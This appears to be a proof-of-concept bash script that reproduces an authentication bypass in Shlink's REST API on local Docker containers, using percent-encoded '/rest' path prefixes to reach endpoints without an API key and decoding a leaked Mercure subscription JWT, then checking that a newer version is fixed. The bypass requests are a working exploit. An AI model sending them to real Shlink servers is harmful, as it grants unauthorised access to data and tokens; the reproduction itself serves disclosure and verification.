#!/usr/bin/env bash
# Local reproduction: Shlink REST auth-middleware bypass via percent-encoded /rest prefix
# Uses official Shlink Docker images, SQLite, dummy Mercure config. No external host contacted.
set -euo pipefail

IMG_OLD="${IMG_OLD:-shlinkio/shlink:4.1.0}"
IMG_NEW="${IMG_NEW:-shlinkio/shlink:5.2.0}"
MERCURE_ARGS=(
  -e MERCURE_PUBLIC_HUB_URL=https://mercure.example.test/.well-known/mercure
  -e MERCURE_INTERNAL_HUB_URL=http://mercure:3000/.well-known/mercure
  -e MERCURE_JWT_SECRET=ChangeThisMercureHubJWTSecretKey_0123456789
)

wait_up() { # $1=port
  for _ in $(seq 1 60); do
    if curl -s -o /dev/null "http://127.0.0.1:$1/rest/health"; then return 0; fi
    sleep 1
  done
  echo "container on :$1 did not become ready" >&2
  return 1
}

start() { # $1=name $2=port $3=image
  docker rm -f "$1" >/dev/null 2>&1 || true
  docker run -d --name "$1" -p "$2:8080" \
    -e DB_DRIVER=sqlite -e DEFAULT_DOMAIN="localhost:$2" \
    "${MERCURE_ARGS[@]}" "$3" >/dev/null
  wait_up "$2"
}

req() { # $1=method/path label, $2=url
  local label="$1" url="$2"
  local body code
  body="$(curl -s --path-as-is -w $'\n%{http_code}' "$url")"
  code="${body##*$'\n'}"
  body="${body%$'\n'*}"
  printf '%-46s -> HTTP %s  %s\n' "$label" "$code" "$(printf '%s' "$body" | head -c 220)"
}

echo "### Shlink $IMG_OLD (vulnerable, ships laminas/laminas-stratigility 3.11.0)"
start sl-old 18080 "$IMG_OLD"
base="http://127.0.0.1:18080"
req "GET /rest/v1/mercure-info          (no key)" "$base/rest/v1/mercure-info"
req "GET /%72est/v1/mercure-info        (no key)" "$base/%72est/v1/mercure-info"
req "GET /r%65st/v1/mercure-info        (no key)" "$base/r%65st/v1/mercure-info"
req "GET /res%74/v1/mercure-info        (no key)" "$base/res%74/v1/mercure-info"
req "GET /rest%2Fv1/mercure-info        (no key)" "$base/rest%2Fv1/mercure-info"
req "GET /rest/v1/short-urls            (no key)" "$base/rest/v1/short-urls"
req "GET /%72est/v1/short-urls          (no key)" "$base/%72est/v1/short-urls"
req "GET /rest/v1/tags                  (no key)" "$base/rest/v1/tags"
req "GET /%72est/v1/tags                (no key)" "$base/%72est/v1/tags"
req "GET /rest/v1/health                (no key)" "$base/rest/v1/health"
req "GET /%72est/v1/health              (no key)" "$base/%72est/v1/health"

echo
echo "### Decoded Mercure subscription JWT returned by /%72est/v1/mercure-info (no API key)"
curl -s --path-as-is "$base/%72est/v1/mercure-info" | python3 -c '
import base64, json, sys
d = json.load(sys.stdin)
t = d["token"].split(".")[1]
t += "=" * (-len(t) % 4)
print("hub  :", d["mercureHubUrl"])
print("exp  :", d["jwtExpiration"])
print("claims:", json.dumps(json.loads(base64.urlsafe_b64decode(t))))
'

echo
echo "### Shlink $IMG_NEW (fixed, ships laminas/laminas-stratigility 4.4.1)"
start sl-new 18081 "$IMG_NEW"
base2="http://127.0.0.1:18081"
req "GET /rest/v1/mercure-info          (no key)" "$base2/rest/v1/mercure-info"
req "GET /%72est/v1/mercure-info        (no key)" "$base2/%72est/v1/mercure-info"
req "GET /%72est/v1/health              (no key)" "$base2/%72est/v1/health"

docker rm -f sl-old sl-new >/dev/null 2>&1 || true
